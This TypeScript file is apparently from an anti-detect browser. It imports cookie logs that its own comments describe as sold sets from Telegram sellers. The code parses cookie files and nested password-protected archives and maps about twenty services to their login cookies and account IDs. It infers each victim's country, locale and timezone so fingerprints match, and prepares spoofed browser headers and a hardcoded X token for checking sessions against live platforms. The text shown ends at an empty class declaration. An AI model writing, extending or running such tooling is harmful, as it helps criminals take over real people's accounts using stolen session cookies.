import fs from "fs";
import path from "path";
import crypto from "crypto";
import { CookieParser } from "./cookieParser";
import {
  openZip,
  zipNeedsPassword,
  ZipPasswordInvalidError,
  ZipPasswordRequiredError,
  type ZipArchive
} from "./zipArchive";
import {
  extractRar,
  isRarPath,
  rarNeedsPassword,
  removeExtracted,
  RarPasswordInvalidError,
  RarPasswordRequiredError
} from "./rarArchive";
import { clampProfileName, PROFILE_NAME_MAX } from "../../shared/limits";
import type {
  CookieLogInspectResult,
  CookiePlatform,
  CookieLogImportOptions,
  CookieLogProgress,
  CookieLogImportResult,
  CookieLogProfileResult,
  ParsedCookie
} from "../../shared/cookies";
import { COUNTRY_OPTIONS, findCountry } from "../../shared/geo";

/**
 * Import profiles from cookie logs.
 *
 * A "log" is anything a seller dumps into a Telegram download: a Netscape
 * cookie file, an EditThisCookie JSON, a Playwright storage state, a folder of
 * those, or a zip (including zips of zips). Every cookie set is parsed,
 * grouped by platform, de-duplicated by account, and optionally tested against
 * the live platform. Only sessions that still answer as logged-in become
 * profiles.
 */

const MAX_FILE_BYTES = 32 * 1024 * 1024;
const MAX_ZIP_DEPTH = 3;
const NETWORK_TIMEOUT_MS = 8_000;
const USER_AGENT =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

interface PlatformInfo {
  label: string;
  icon: string;
  identity: string[];
  required: string[][];
  domains: string[];
}

const PLATFORM_INFO: Record<CookiePlatform, PlatformInfo> = {
  facebook: {
    label: "Facebook",
    icon: "social:facebook",
    identity: ["c_user"],
    required: [["c_user"], ["xs"]],
    domains: ["facebook.com", "fb.com", "fbcdn.net", "messenger.com"]
  },
  tiktok: {
    label: "TikTok",
    icon: "social:tiktok",
    identity: ["uid_tt", "uid_tt_ss", "sessionid", "sessionid_ss"],
    required: [
      ["sessionid", "sessionid_ss"],
      ["uid_tt", "uid_tt_ss", "sid_tt"]
    ],
    domains: ["tiktok.com", "tiktokv.com", "tiktokw.us", "byteoversea.com", "ibytedtos.com"]
  },
  instagram: {
    label: "Instagram",
    icon: "social:instagram",
    identity: ["ds_user_id", "ds_user"],
    required: [["sessionid"], ["ds_user_id", "ds_user"]],
    domains: ["instagram.com", "cdninstagram.com", "ig.me"]
  },
  twitter: {
    label: "X (Twitter)",
    icon: "social:x",
    identity: ["twid", "auth_token"],
    required: [["auth_token"], ["ct0"]],
    domains: ["twitter.com", "x.com", "t.co", "twimg.com"]
  },
  google: {
    label: "Google",
    icon: "social:google",
    identity: ["SID", "__Secure-1PSID", "__Secure-3PSID"],
    required: [["SID", "__Secure-1PSID", "__Secure-3PSID"]],
    domains: ["google.com", "google.co", "gstatic.com", "googleusercontent.com"]
  },
  youtube: {
    label: "YouTube",
    icon: "social:youtube",
    identity: ["SID", "__Secure-1PSID", "__Secure-3PSID"],
    required: [["SID", "__Secure-1PSID", "__Secure-3PSID"]],
    domains: ["youtube.com", "youtu.be", "ytimg.com"]
  },
  linkedin: {
    label: "LinkedIn",
    icon: "social:linkedin",
    identity: ["li_at"],
    required: [["li_at"]],
    domains: ["linkedin.com", "licdn.com"]
  },
  reddit: {
    label: "Reddit",
    icon: "social:reddit",
    identity: ["reddit_session"],
    required: [["reddit_session"]],
    domains: ["reddit.com", "redd.it", "redditstatic.com"]
  },
  discord: {
    label: "Discord",
    icon: "social:discord",
    identity: ["token", "__Secure-next-auth.session-token"],
    required: [["token", "__Secure-next-auth.session-token"]],
    domains: ["discord.com", "discordapp.com", "discord.gg"]
  },
  snapchat: {
    label: "Snapchat",
    icon: "social:snapchat",
    identity: ["sc-a-token", "sc_at"],
    required: [["sc-a-token", "sc_at"]],
    domains: ["snapchat.com", "snap.com", "sc-cdn.net"]
  },
  telegram: {
    label: "Telegram",
    icon: "social:telegram",
    identity: ["stel_ssid", "stel_token"],
    required: [["stel_ssid", "stel_token"]],
    domains: ["telegram.org", "t.me", "telegram.me", "telesco.pe"]
  },
  spotify: {
    label: "Spotify",
    icon: "social:spotify",
    identity: ["sp_dc"],
    required: [["sp_dc"]],
    domains: ["spotify.com", "scdn.co", "spotifycdn.com"]
  },
  netflix: {
    label: "Netflix",
    icon: "social:netflix",
    identity: ["NetflixId"],
    required: [["NetflixId"]],
    domains: ["netflix.com", "nflxvideo.net", "nflximg.net"]
  },
  amazon: {
    label: "Amazon",
    icon: "social:amazon",
    identity: ["session-id", "at-acb", "x-main"],
    required: [["session-id"], ["at-acb", "x-main", "sess-at-acb"]],
    domains: ["amazon.com", "amazon.co", "amazonaws.com", "media-amazon.com"]
  },
  github: {
    label: "GitHub",
    icon: "social:github",
    identity: ["user_session", "logged_in"],
    required: [["user_session", "logged_in"]],
    domains: ["github.com", "githubusercontent.com", "githubassets.com"]
  },
  microsoft: {
    label: "Microsoft",
    icon: "social:microsoft",
    identity: ["__Host-MSAAUTH", "ESTSAUTH", "MSPAuth"],
    required: [["__Host-MSAAUTH", "ESTSAUTH", "MSPAuth", "RPSSecAuth"]],
    domains: ["microsoft.com", "live.com", "office.com", "outlook.com", "msn.com", "microsoftonline.com"]
  },
  apple: {
    label: "Apple",
    icon: "social:apple",
    identity: ["myacinfo"],
    required: [["myacinfo"]],
    domains: ["apple.com", "icloud.com", "apple-cloudkit.com"]
  },
  pinterest: {
    label: "Pinterest",
    icon: "social:pinterest",
    identity: ["_auth", "_pinterest_sess"],
    required: [["_auth", "_pinterest_sess"]],
    domains: ["pinterest.com", "pinimg.com"]
  },
  twitch: {
    label: "Twitch",
    icon: "social:twitch",
    identity: ["auth-token"],
    required: [["auth-token"]],
    domains: ["twitch.tv", "twitchcdn.net", "ttvnw.net"]
  },
  whatsapp: {
    label: "WhatsApp",
    icon: "social:whatsapp",
    identity: ["wa_ul", "wa_bus_acl"],
    required: [["wa_ul", "wa_bus_acl"]],
    domains: ["whatsapp.com", "whatsapp.net", "wa.me"]
  },
  unknown: {
    label: "Cookies",
    icon: "🍪",
    identity: [],
    required: [[]],
    domains: []
  }
};

/** Where to log in, used for the short profile description. */
const PLATFORM_LOGIN: Record<CookiePlatform, string | undefined> = {
  facebook: "facebook.com",
  tiktok: "tiktok.com",
  instagram: "instagram.com",
  twitter: "x.com",
  google: "google.com",
  youtube: "youtube.com",
  linkedin: "linkedin.com",
  reddit: "reddit.com",
  discord: "discord.com",
  snapchat: "snapchat.com",
  telegram: "web.telegram.org",
  spotify: "open.spotify.com",
  netflix: "netflix.com",
  amazon: "amazon.com",
  github: "github.com",
  microsoft: "microsoft.com",
  apple: "appleid.apple.com",
  pinterest: "pinterest.com",
  twitch: "twitch.tv",
  whatsapp: "web.whatsapp.com",
  unknown: undefined
};

const FILENAME_HINTS: Array<[RegExp, CookiePlatform]> = [
  [/facebook|\bfb\b|facebk|messenger/i, "facebook"],
  [/tiktok|tik_tok|tik-tok|douyin/i, "tiktok"],
  [/instagram|\big\b|insta/i, "instagram"],
  [/twitter|\bx\.com\b|\bx_twitter\b|\btwitter\b/i, "twitter"],
  [/youtube|\byt\b/i, "youtube"],
  [/google|gmail|youtube/i, "google"],
  [/linkedin/i, "linkedin"],
  [/reddit/i, "reddit"],
  [/discord/i, "discord"],
  [/snapchat|snap\b/i, "snapchat"],
  [/telegram/i, "telegram"],
  [/spotify/i, "spotify"],
  [/netflix/i, "netflix"],
  [/amazon|\baws\b/i, "amazon"],
  [/github/i, "github"],
  [/microsoft|outlook|hotmail|live\.com|office365/i, "microsoft"],
  [/apple|icloud/i, "apple"],
  [/pinterest/i, "pinterest"],
  [/twitch/i, "twitch"],
  [/whatsapp/i, "whatsapp"]
];

const DOMAIN_HINTS: Array<[string, CookiePlatform]> = Object.entries(PLATFORM_INFO)
  .flatMap(([platform, info]) => info.domains.map((domain) => [domain, platform as CookiePlatform] as [string, CookiePlatform]))
  .sort((a, b) => b[0].length - a[0].length);

const LANGUAGE_COUNTRY: Record<string, string> = {
  en: "US",
  es: "ES",
  pt: "BR",
  fr: "FR",
  de: "DE",
  it: "IT",
  nl: "NL",
  tr: "TR",
  ru: "RU",
  uk: "UA",
  ar: "SA",
  fa: "IR",
  ur: "PK",
  hi: "IN",
  bn: "BD",
  id: "ID",
  ms: "MY",
  th: "TH",
  vi: "VN",
  ja: "JP",
  ko: "KR",
  zh: "CN",
  pl: "PL",
  sv: "SE",
  no: "NO",
  da: "DK",
  fi: "FI",
  el: "GR",
  he: "IL",
  ro: "RO",
  cs: "CZ",
  hu: "HU",
  bg: "BG",
  hr: "HR",
  sr: "RS",
  sk: "SK",
  sl: "SI",
  lt: "LT",
  lv: "LV",
  et: "EE",
  ka: "GE",
  hy: "AM",
  az: "AZ",
  kk: "KZ",
  uz: "UZ",
  my: "MM",
  km: "KH",
  lo: "LA",
  ne: "NP",
  si: "LK",
  ta: "IN",
  te: "IN",
  ml: "IN",
  sw: "KE",
  am: "ET",
  so: "SO",
  ha: "NG",
  yo: "NG",
  ig: "NG",
  zu: "ZA",
  af: "ZA"
};

/**
 * Countries missing from the Quick Profile list still need a coherent
 * timezone/locale. These are the ones that show up most in sold cookie sets.
 */
const EXTRA_COUNTRIES: Record<string, { timezone: string; locale: string }> = {
  PK: { timezone: "Asia/Karachi", locale: "ur-PK" },
  BD: { timezone: "Asia/Dhaka", locale: "bn-BD" },
  NP: { timezone: "Asia/Kathmandu", locale: "ne-NP" },
  LK: { timezone: "Asia/Colombo", locale: "en-LK" },
  MM: { timezone: "Asia/Yangon", locale: "my-MM" },
  KH: { timezone: "Asia/Phnom_Penh", locale: "km-KH" },
  LA: { timezone: "Asia/Vientiane", locale: "lo-LA" },
  BN: { timezone: "Asia/Brunei", locale: "ms-BN" },
  MV: { timezone: "Indian/Maldives", locale: "en-MV" },
  AF: { timezone: "Asia/Kabul", locale: "fa-AF" },
  IR: { timezone: "Asia/Tehran", locale: "fa-IR" },
  IQ: { timezone: "Asia/Baghdad", locale: "ar-IQ" },
  JO: { timezone: "Asia/Amman", locale: "ar-JO" },
  LB: { timezone: "Asia/Beirut", locale: "ar-LB" },
  KW: { timezone: "Asia/Kuwait", locale: "ar-KW" },
  QA: { timezone: "Asia/Qatar", locale: "ar-QA" },
  BH: { timezone: "Asia/Bahrain", locale: "ar-BH" },
  OM: { timezone: "Asia/Muscat", locale: "ar-OM" },
  YE: { timezone: "Asia/Aden", locale: "ar-YE" },
  SY: { timezone: "Asia/Damascus", locale: "ar-SY" },
  AM: { timezone: "Asia/Yerevan", locale: "hy-AM" },
  GE: { timezone: "Asia/Tbilisi", locale: "ka-GE" },
  AZ: { timezone: "Asia/Baku", locale: "az-AZ" },
  KZ: { timezone: "Asia/Almaty", locale: "ru-KZ" },
  UZ: { timezone: "Asia/Tashkent", locale: "uz-UZ" },
  KG: { timezone: "Asia/Bishkek", locale: "ru-KG" },
  TJ: { timezone: "Asia/Dushanbe", locale: "ru-TJ" },
  TM: { timezone: "Asia/Ashgabat", locale: "tk-TM" },
  MN: { timezone: "Asia/Ulaanbaatar", locale: "mn-MN" },
  ET: { timezone: "Africa/Addis_Ababa", locale: "am-ET" },
  TZ: { timezone: "Africa/Dar_es_Salaam", locale: "sw-TZ" },
  UG: { timezone: "Africa/Kampala", locale: "en-UG" },
  GH: { timezone: "Africa/Accra", locale: "en-GH" },
  CI: { timezone: "Africa/Abidjan", locale: "fr-CI" },
  SN: { timezone: "Africa/Dakar", locale: "fr-SN" },
  CM: { timezone: "Africa/Douala", locale: "fr-CM" },
  DZ: { timezone: "Africa/Algiers", locale: "ar-DZ" },
  MA: { timezone: "Africa/Casablanca", locale: "ar-MA" },
  TN: { timezone: "Africa/Tunis", locale: "ar-TN" },
  LY: { timezone: "Africa/Tripoli", locale: "ar-LY" },
  SD: { timezone: "Africa/Khartoum", locale: "ar-SD" },
  AO: { timezone: "Africa/Luanda", locale: "pt-AO" },
  MZ: { timezone: "Africa/Maputo", locale: "pt-MZ" },
  ZW: { timezone: "Africa/Harare", locale: "en-ZW" },
  ZM: { timezone: "Africa/Lusaka", locale: "en-ZM" },
  BW: { timezone: "Africa/Gaborone", locale: "en-BW" },
  NA: { timezone: "Africa/Windhoek", locale: "en-NA" },
  MU: { timezone: "Indian/Mauritius", locale: "en-MU" },
  MG: { timezone: "Indian/Antananarivo", locale: "fr-MG" },
  RW: { timezone: "Africa/Kigali", locale: "en-RW" },
  SO: { timezone: "Africa/Mogadishu", locale: "so-SO" },
  CU: { timezone: "America/Havana", locale: "es-CU" },
  DO: { timezone: "America/Santo_Domingo", locale: "es-DO" },
  GT: { timezone: "America/Guatemala", locale: "es-GT" },
  HN: { timezone: "America/Tegucigalpa", locale: "es-HN" },
  SV: { timezone: "America/El_Salvador", locale: "es-SV" },
  NI: { timezone: "America/Managua", locale: "es-NI" },
  CR: { timezone: "America/Costa_Rica", locale: "es-CR" },
  PA: { timezone: "America/Panama", locale: "es-PA" },
  EC: { timezone: "America/Guayaquil", locale: "es-EC" },
  PE: { timezone: "America/Lima", locale: "es-PE" },
  BO: { timezone: "America/La_Paz", locale: "es-BO" },
  PY: { timezone: "America/Asuncion", locale: "es-PY" },
  UY: { timezone: "America/Montevideo", locale: "es-UY" },
  VE: { timezone: "America/Caracas", locale: "es-VE" },
  JM: { timezone: "America/Jamaica", locale: "en-JM" },
  TT: { timezone: "America/Port_of_Spain", locale: "en-TT" },
  BS: { timezone: "America/Nassau", locale: "en-BS" },
  BB: { timezone: "America/Barbados", locale: "en-BB" },
  PR: { timezone: "America/Puerto_Rico", locale: "en-PR" },
  MO: { timezone: "Asia/Macau", locale: "zh-MO" }
};

const KNOWN_COUNTRY_CODES = new Set([
  ...COUNTRY_OPTIONS.map((country) => country.code),
  ...Object.keys(EXTRA_COUNTRIES)
]);

const KNOWN_COUNTRY_NAMES = new Map<string, string>([
  ...COUNTRY_OPTIONS.map((country) => [country.name.toLowerCase(), country.code] as [string, string]),
  ["united states of america", "US"],
  ["usa", "US"],
  ["u.s.a", "US"],
  ["uk", "GB"],
  ["great britain", "GB"],
  ["england", "GB"],
  ["south korea", "KR"],
  ["korea", "KR"],
  ["russia", "RU"],
  ["vietnam", "VN"],
  ["viet nam", "VN"],
  ["czech republic", "CZ"],
  ["uae", "AE"],
  ["pakistan", "PK"],
  ["bangladesh", "BD"],
  ["nepal", "NP"],
  ["sri lanka", "LK"],
  ["myanmar", "MM"],
  ["cambodia", "KH"],
  ["laos", "LA"],
  ["brunei", "BN"],
  ["maldives", "MV"],
  ["afghanistan", "AF"],
  ["iran", "IR"],
  ["iraq", "IQ"],
  ["jordan", "JO"],
  ["lebanon", "LB"],
  ["kuwait", "KW"],
  ["qatar", "QA"],
  ["bahrain", "BH"],
  ["oman", "OM"],
  ["yemen", "YE"],
  ["syria", "SY"],
  ["armenia", "AM"],
  ["georgia", "GE"],
  ["azerbaijan", "AZ"],
  ["kazakhstan", "KZ"],
  ["uzbekistan", "UZ"],
  ["kyrgyzstan", "KG"],
  ["tajikistan", "TJ"],
  ["turkmenistan", "TM"],
  ["mongolia", "MN"],
  ["ethiopia", "ET"],
  ["tanzania", "TZ"],
  ["uganda", "UG"],
  ["ghana", "GH"],
  ["ivory coast", "CI"],
  ["senegal", "SN"],
  ["cameroon", "CM"],
  ["algeria", "DZ"],
  ["morocco", "MA"],
  ["tunisia", "TN"],
  ["libya", "LY"],
  ["sudan", "SD"],
  ["angola", "AO"],
  ["mozambique", "MZ"],
  ["zimbabwe", "ZW"],
  ["zambia", "ZM"],
  ["botswana", "BW"],
  ["namibia", "NA"],
  ["mauritius", "MU"],
  ["madagascar", "MG"],
  ["rwanda", "RW"],
  ["somalia", "SO"],
  ["cuba", "CU"],
  ["dominican republic", "DO"],
  ["guatemala", "GT"],
  ["honduras", "HN"],
  ["el salvador", "SV"],
  ["nicaragua", "NI"],
  ["costa rica", "CR"],
  ["panama", "PA"],
  ["ecuador", "EC"],
  ["peru", "PE"],
  ["bolivia", "BO"],
  ["paraguay", "PY"],
  ["uruguay", "UY"],
  ["venezuela", "VE"],
  ["jamaica", "JM"],
  ["trinidad", "TT"],
  ["bahamas", "BS"],
  ["barbados", "BB"],
  ["puerto rico", "PR"],
  ["macau", "MO"]
]);

const NETWORK_PLATFORMS = new Set<CookiePlatform>([
  "facebook",
  "tiktok",
  "instagram",
  "twitter",
  "google",
  "youtube",
  "linkedin",
  "reddit"
]);

const X_BEARER =
  "AAAAAAAAAAAAAAAAAAAAANRILgAAAAAAnNwIzUejRCOuH5E6I8xnZz4puTs%3D1Zv7ttfk8LF81IUq16cHjhLTvJu4FA33AGWWjCpTnA";

interface Candidate {
  platform: CookiePlatform;
  cookies: ParsedCookie[];
  source: string;
  key: string;
  account?: string;
  displayName: string;
  country?: string;
  timezone?: string;
  locale?: string;
  /** Site to visit, e.g. "tiktok.com" or, for unknown sets, the cookie host. */
  login?: string;
  icon: string;
  expiresAt?: number;
  requiredPresent: boolean;
  expired: boolean;
  score: number;
  valid: boolean;
  tested: boolean;
  /** The platform itself answered as logged in (not a checkpoint page). */
  verified: boolean;
  reason?: string;
}

export interface CookieLogHooks {
  createProfile: (input: {
    name: string;
    note: string;
    icon: string;
    fingerprintJson?: string;
    expectedGeoJson?: string;
    source: string;
  }) => { id: string };
  importCookies: (profileId: string, cookies: ParsedCookie[]) => void;
  generateFingerprint?: (geo: { country?: string; timezone?: string; locale?: string }) => unknown;
  existingNames?: string[];
  /** Already-imported identities as `platform:account`, so re-scans stay idempotent. */
  existingAccounts?: Iterable<string>;
  /** Called after the profile row and its cookies exist (e.g. write pending marker). */
  onProfileCreated?: (profileId: string) => void;
}

interface ScanState {
  scanned: number;
  parsedSets: number;
  candidates: Candidate[];
  errors: string[];
  maxFiles: number;
  aborted: boolean;
  /** Archives that asked for a password we did not have (or a wrong one). */
  needsPassword: string[];
  /** Emits a scan progress event at most every few hundred files. */
  onScan?: (scanned: number) => void;
}

function normalizeName(value: string): string {
  return value.replace(/\s+/g, " ").trim();
}

function cookieValue(cookies: ParsedCookie[], names: string[]): string | undefined {
  for (const name of names) {
    const cookie = cookies.find((item) => item.name === name && item.value);
    if (cookie) return cookie.value;
  }
  return undefined;
}

function decode(value: string | undefined): string {
  if (!value) return "";
  try {
    return decodeURIComponent(value);
  } catch {
    return value;
  }
}

function emailFrom(text: string): string | undefined {
  const match = text.match(/[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}/i);
  if (!match) return undefined;
  // Log packs often prefix the address with an index ("028_user@school.edu")
  // or an exporter tag ("cookie-editor_user@school.edu"). Strip both so the
  // same account from two files de-duplicates, and drop a trailing file
  // extension the greedy domain match may have swallowed ("...edu.json").
  const cleaned = match[0].replace(/\.(?:json|txt|zip)$/i, "");
  const [local, domain] = cleaned.split("@");
  return `${local.replace(/^\d+[_-]+/, "").replace(/^cookie-editor[_-]+/i, "")}@${domain}`;
}

function platformFromFilename(filename: string): CookiePlatform | undefined {
  // Only the entry name and its immediate folder are hints. Testing the whole
  // label used to match the download folder itself ("Telegram Desktop") and
  // turn every cookie set into a Telegram one.
  // A zip label is "archive.zip!folder/file.txt", so the entry's own folder is
  // a hint. A plain path is absolute, so only the file name is safe there.
  const entryPath = filename.includes("!") ? filename.split("!").pop() : undefined;
  const parts = (entryPath || filename).replace(/\\/g, "/").split("/").filter(Boolean);
  const hints = (entryPath ? [parts[parts.length - 1], parts[parts.length - 2]] : [parts[parts.length - 1]])
    .filter(Boolean) as string[];
  for (const hint of hints) {
    for (const [pattern, platform] of FILENAME_HINTS) {
      if (pattern.test(hint)) return platform;
    }
  }
  return undefined;
}

/** Best guess at the site a set belongs to, for platforms we do not know. */
function dominantDomain(cookies: ParsedCookie[]): string | undefined {
  const counts = new Map<string, number>();
  for (const cookie of cookies) {
    const host = cookie.domain.replace(/^\./, "").toLowerCase().replace(/^www\./, "");
    if (!host || host === "localhost" || /^\d+\.\d+\.\d+\.\d+$/.test(host)) continue;
    counts.set(host, (counts.get(host) || 0) + 1);
  }
  let best: string | undefined;
  let bestCount = 0;
  for (const [host, count] of counts) {
    if (count > bestCount) {
      best = host;
      bestCount = count;
    }
  }
  return best;
}

function platformFromDomain(domain: string): CookiePlatform | undefined {
  const host = domain.toLowerCase().replace(/^\./, "");
  for (const [suffix, platform] of DOMAIN_HINTS) {
    if (host === suffix || host.endsWith(`.${suffix}`)) return platform;
  }
  return undefined;
}

function splitNetscapeBlocks(content: string): string[] {
  const marker = "# Netscape HTTP Cookie File";
  if (!content.includes(marker)) return [content];
  const chunks = content.split(marker);
  return chunks
    .map((chunk, index) => (index === 0 ? chunk : `${marker}${chunk}`))
    .filter((chunk) => chunk.includes("\t"));
}

function countryFromLocale(locale: string): string | undefined {
  const match = locale.match(/^([a-z]{2,3})[_-]([a-z]{2})$/i);
  if (match) {
    const region = match[2].toUpperCase();
    if (region === "LA") return "MX";
    if (KNOWN_COUNTRY_CODES.has(region)) return region;
    return region;
  }
  const language = locale.split(/[_-]/)[0].toLowerCase();
  return LANGUAGE_COUNTRY[language];
}

function localeForCountry(code: string): string | undefined {
  const option = findCountry(code);
  if (option) return option.locale;
  const extra = EXTRA_COUNTRIES[code];
  if (extra) return extra.locale;
  const language = Object.entries(LANGUAGE_COUNTRY).find(([, country]) => country === code)?.[0];
  return language ? `${language}-${code}` : undefined;
}

function geoForCountry(code: string): { country: string; timezone?: string; locale?: string } | undefined {
  const upper = code.toUpperCase();
  const option = findCountry(upper);
  if (option) return { country: option.code, timezone: option.timezone, locale: option.locale };
  const extra = EXTRA_COUNTRIES[upper];
  if (extra) return { country: upper, timezone: extra.timezone, locale: extra.locale };
  const locale = localeForCountry(upper);
  if (locale) return { country: upper, locale };
  return undefined;
}

function inferGeo(
  cookies: ParsedCookie[],
  text: string,
  filename: string
): { country?: string; timezone?: string; locale?: string } {
  const values = new Map<string, string>();
  for (const cookie of cookies) {
    if (!cookie.name) continue;
    values.set(cookie.name.toLowerCase(), decode(cookie.value));
  }

  const countryCandidates: string[] = [];
  const localeCandidates: string[] = [];

  const storeCountry = values.get("store-country-code") || values.get("country") || values.get("countrycode");
  if (storeCountry && /^[a-z]{2}$/i.test(storeCountry)) countryCandidates.push(storeCountry.toUpperCase());

  for (const name of ["locale", "lang", "language", "ig_lang", "intl_locale", "_locale", "fb_locale", "client_locale", "lc"]) {
    const value = values.get(name);
    if (value) localeCandidates.push(value);
  }

  // Domain ccTLDs are weaker evidence than an explicit locale, but they are
  // still better than guessing when the cookie jar has no locale at all.
  for (const cookie of cookies) {
    const host = cookie.domain.toLowerCase().replace(/^\./, "");
    const match = host.match(/\.([a-z]{2})$/);
    if (match && KNOWN_COUNTRY_CODES.has(match[1].toUpperCase())) {
      countryCandidates.push(match[1].toUpperCase());
    }
  }

  const haystack = `${filename}\n${text.slice(0, 4000)}`;
  for (const [name, code] of KNOWN_COUNTRY_NAMES) {
    if (new RegExp(`\\b${name.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}\\b`, "i").test(haystack)) {
      countryCandidates.push(code);
    }
  }
  const explicitCountry = haystack.match(/\b(?:country|geo|location|countrycode)\s*[:=_-]\s*([a-z]{2})\b/i);
  if (explicitCountry) countryCandidates.push(explicitCountry[1].toUpperCase());
  const bracketCountry = haystack.match(/[\[(_-]([A-Z]{2})[\])_-]/);
  if (bracketCountry && KNOWN_COUNTRY_CODES.has(bracketCountry[1])) {
    countryCandidates.push(bracketCountry[1]);
  }

  let country = countryCandidates.find((code) => KNOWN_COUNTRY_CODES.has(code));
  let locale = localeCandidates.map((value) => value.trim()).find((value) => /^[a-z]{2,3}([_-][a-z]{2})?$/i.test(value));

  if (!country && locale) country = countryFromLocale(locale);
  if (country && !locale) locale = localeForCountry(country);
  if (!country && locale) {
    const derived = countryFromLocale(locale);
    if (derived) country = derived;
  }
  if (!country) {
    const email = emailFrom(haystack);
    const tld = email?.match(/\.([a-z]{2})$/i)?.[1]?.toUpperCase();
    if (tld && KNOWN_COUNTRY_CODES.has(tld)) country = tld;
  }

  if (country) {
    const geo = geoForCountry(country);
    if (geo) return geo;
  }
  if (locale) {
    const derived = countryFromLocale(locale);
    if (derived) {
      const geo = geoForCountry(derived);
      if (geo) return geo;
    }
  }
  return {};
}

function accountFor(platform: CookiePlatform, cookies: ParsedCookie[], text: string, filename: string): string | undefined {
  const value = (names: string[]) => cookieValue(cookies, names);
  const email = emailFrom(text) || emailFrom(filename);

  switch (platform) {
    case "facebook":
      return value(["c_user"]);
    case "tiktok":
      return value(["uid_tt_ss", "uid_tt", "sessionid_ss", "sessionid"])?.slice(0, 24);
    case "instagram":
      return value(["ds_user", "ds_user_id"]);
    case "twitter":
      return value(["twid"])?.match(/u=(\d+)/)?.[1] || value(["auth_token"])?.slice(0, 12);
    case "google":
    case "youtube":
    case "microsoft":
      return email;
    case "linkedin":
      return value(["li_at"])?.slice(0, 12);
    case "reddit":
      return value(["reddit_session"])?.slice(0, 12);
    case "discord":
      return value(["token", "__Secure-next-auth.session-token"])?.slice(0, 12);
    case "snapchat":
      return value(["sc-a-token", "sc_at"])?.slice(0, 12);
    case "telegram":
      return value(["stel_ssid", "stel_token"])?.slice(0, 12);
    case "spotify":
      return value(["sp_dc"])?.slice(0, 12);
    case "netflix":
      return value(["NetflixId"])?.slice(0, 12);
    case "amazon":
      return value(["session-id"])?.slice(0, 12);
    case "github":
      return value(["user_session"])?.slice(0, 12);
    case "apple":
      return value(["myacinfo"])?.slice(0, 12);
    case "pinterest":
      return value(["_pinterest_sess", "_auth"])?.slice(0, 12);
    case "twitch":
      return value(["auth-token"])?.slice(0, 12);
    case "whatsapp":
      return value(["wa_ul", "wa_bus_acl"])?.slice(0, 12);
    default:
      return email;
  }
}

function stem(value: string): string {
  return path
    .basename(value)
    .replace(/\.(txt|json|zip)$/i, "")
    .replace(/[_-]+/g, " ")
    .replace(/\s+/g, " ")
    .trim()
    .slice(0, 60);
}

function identityKey(platform: CookiePlatform, cookies: ParsedCookie[], text: string, filename: string): string {
  const account = accountFor(platform, cookies, text, filename);
  if (account) return `${platform}:${account}`;
  const fingerprint = cookies
    .map((cookie) => `${cookie.name}=${cookie.value}`)
    .sort()
    .join("|");
  return `${platform}:${crypto.createHash("sha1").update(fingerprint).digest("hex")}`;
}

function requiredPresent(platform: CookiePlatform, cookies: ParsedCookie[]): boolean {
  const names = new Set(cookies.map((cookie) => cookie.name));
  const groups = PLATFORM_INFO[platform].required;
  if (platform === "unknown") return cookies.length > 0;
  return groups.every((group) => group.some((name) => names.has(name)));
}

function isExpiredSet(platform: CookiePlatform, cookies: ParsedCookie[]): boolean {
  const identity = PLATFORM_INFO[platform].identity;
  if (identity.length === 0) return false;
  const relevant = cookies.filter((cookie) => identity.includes(cookie.name));
  if (relevant.length === 0) return false;
  const withExpiry = relevant.filter((cookie) => typeof cookie.expires === "number" && cookie.expires > 0);
  if (withExpiry.length === 0) return false;
  const now = Date.now();
  return withExpiry.every((cookie) => (cookie.expires as number) < now);
}

/** Cheap, offline sanity check used when a platform has no online validator. */
function structuralProblem(platform: CookiePlatform, cookies: ParsedCookie[]): string | undefined {
  if (cookies.length < 2) return "only one cookie";
  if (platform === "unknown") return cookies.length >= 3 ? undefined : "unrecognised platform";
  if (isExpiredSet(platform, cookies)) return "expired";
  if (!requiredPresent(platform, cookies)) return "missing login cookies";
  return undefined;
}

/**
 * Drop the junk before it reaches a profile: dead cookies (unless they are the
 * login cookie itself) and exact duplicates. Keeps the set small and honest.
 */
function pruneCookies(platform: CookiePlatform, cookies: ParsedCookie[]): ParsedCookie[] {
  const info = PLATFORM_INFO[platform];
  const protectedNames = new Set<string>([...info.identity, ...info.required.flat()]);
  const now = Date.now();
  const seen = new Set<string>();
  const kept: ParsedCookie[] = [];
  for (const cookie of cookies) {
    if (!cookie.name) continue;
    const expired = typeof cookie.expires === "number" && cookie.expires > 0 && cookie.expires < now;
    if (expired && !protectedNames.has(cookie.name)) continue;
    const key = `${cookie.domain}|${cookie.name}|${cookie.path}`;
    if (seen.has(key)) continue;
    seen.add(key);
    kept.push(cookie);
  }
  return kept;
}

/** Short profile description: country, account, and where to log in. */
export function shortProfileNote(
  platform: CookiePlatform,
  country: string | undefined,
  account: string | undefined,
  login: string | undefined = PLATFORM_LOGIN[platform]
): string {
  const parts: string[] = [];
  if (country) parts.push(country);
  if (account) parts.push(account);
  if (login) parts.push(`visit ${login}`);
  return parts.join(" · ").slice(0, 120);
}

function noteFor(candidate: Candidate): string {
  return shortProfileNote(candidate.platform, candidate.country, candidate.account, candidate.login);
}

function latestExpiry(cookies: ParsedCookie[]): number | undefined {
  let latest = 0;
  for (const cookie of cookies) {
    if (cookie.expires && cookie.expires > latest) latest = cookie.expires;
  }
  return latest || undefined;
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function cookieHeader(cookies: ParsedCookie[]): string {
  return cookies
    .filter((cookie) => cookie.name)
    .map((cookie) => `${cookie.name}=${cookie.value}`)
    .join("; ");
}

function browserHeaders(cookies: ParsedCookie[], accept: string): Record<string, string> {
  return {
    cookie: cookieHeader(cookies),
    "user-agent": USER_AGENT,
    accept,
    "accept-language": "en-US,en;q=0.9",
    "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "document",
    "sec-fetch-mode": "navigate",
    "sec-fetch-site": "none",
    "sec-fetch-user": "?1",
    "upgrade-insecure-requests": "1"
  };
}

async function fetchWithTimeout(url: string, init: RequestInit): Promise<Response> {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), NETWORK_TIMEOUT_MS);
  try {
    return await fetch(url, { ...init, signal: controller.signal });
  } finally {
    clearTimeout(timer);
  }
}

export class CookieLogImporter {
